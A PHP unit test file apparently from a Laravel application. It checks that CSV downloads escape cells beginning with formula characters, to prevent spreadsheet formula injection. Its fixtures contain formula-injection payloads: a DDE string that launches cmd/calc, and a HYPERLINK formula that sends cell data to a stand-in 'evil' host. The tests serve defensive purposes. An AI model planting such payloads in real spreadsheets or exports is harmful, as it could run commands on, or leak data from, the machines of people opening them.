<?php

/**
 * CSV downloads run through StorageHelper::downloader, which detects
 * the .csv extension and pipes bytes through EscapeFormula so cells
 * starting with `=`, `+`, `-`, `@`, tab, or CR get a leading backtick.
 * Prevents Excel / LibreOffice / Sheets from evaluating attacker-
 * controlled formulas on open (CWE-1236). Non-CSV downloads bypass
 * the sanitize entirely.
 */

namespace Tests\Unit\Helpers;

use App\Helpers\StorageHelper;
use Illuminate\Support\Facades\Storage;
use Symfony\Component\HttpFoundation\StreamedResponse;

function captureStreamedBody(StreamedResponse $response): string
{
    ob_start();
    $response->sendContent();

    return (string) ob_get_clean();
}

test('csv download escapes formula starter cells', function () {
    Storage::fake('local');

    $csv = "name,payload\n"
        ."harmless,plain text\n"
        ."exploit,\"=cmd|' /C calc'!A0\"\n"
        ."plus,\"+HYPERLINK(\"\"http://evil\"\"&A1,\"\"click\"\")\"\n"
        ."at,@SUM(1+1)\n";

    Storage::disk('local')->put('malicious.csv', $csv);

    $response = StorageHelper::downloader('malicious.csv', 'local');
    expect($response)->toBeInstanceOf(StreamedResponse::class);

    $body = captureStreamedBody($response);

    expect($body)->toContain('`=cmd');
    expect($body)->toContain('`+HYPERLINK');
    expect($body)->toContain('`@SUM');
    expect($body)->not->toContain(',=cmd');
    expect($body)->not->toContain(',+HYPERLINK');
    expect($body)->not->toContain(',@SUM');
    // League CSV Writer re-quotes cells containing whitespace, so
    // the harmless row lands as `harmless,"plain text"` after the
    // round trip. Assert on the leading token to confirm the row
    // still ships intact rather than the exact serialization.
    expect($body)->toContain('harmless,');
    expect($body)->toContain('plain text');
});

test('csv sanitize can be disabled via app escape formulas false', function () {
    Storage::fake('local');
    config()->set('app.escape_formulas', false);

    Storage::disk('local')->put('opt-out.csv', "name,payload\nexploit,=cmd|' /C calc'!A0\n");

    $response = StorageHelper::downloader('opt-out.csv', 'local');

    // With the flag explicitly disabled, downloader returns the
    // driver's raw download response rather than the streamed
    // sanitized one — we assert on that shape rather than the body.
    expect($response)->not->toBeInstanceOf(StreamedResponse::class);
});

test('non csv download is not streamed through sanitizer', function () {
    Storage::fake('local');
    Storage::disk('local')->put('receipt.pdf', '%PDF-1.4 fake pdf bytes');

    $response = StorageHelper::downloader('receipt.pdf', 'local');

    // Non-CSV skips the sanitize branch entirely and returns the
    // driver's download response (BinaryFileResponse for local).
    expect($response)->not->toBeInstanceOf(StreamedResponse::class);
});
